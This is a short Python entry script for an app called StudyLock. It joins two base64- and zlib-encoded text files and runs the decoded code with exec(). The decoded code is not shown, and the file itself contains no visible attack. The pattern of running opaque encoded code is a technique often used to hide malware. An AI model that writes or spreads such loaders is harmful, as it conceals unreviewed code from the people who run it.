"""StudyLock entry — joins payload halves and runs the full app body."""
from __future__ import annotations
import base64, zlib
from pathlib import Path

_pkg = Path(__file__).resolve().parent / "studylock"
code = zlib.decompress(base64.b64decode(
    (_pkg / "payload_a.txt").read_text(encoding="utf-8")
    + (_pkg / "payload_b.txt").read_text(encoding="utf-8")
))
exec(compile(code, __file__, "exec"), globals())
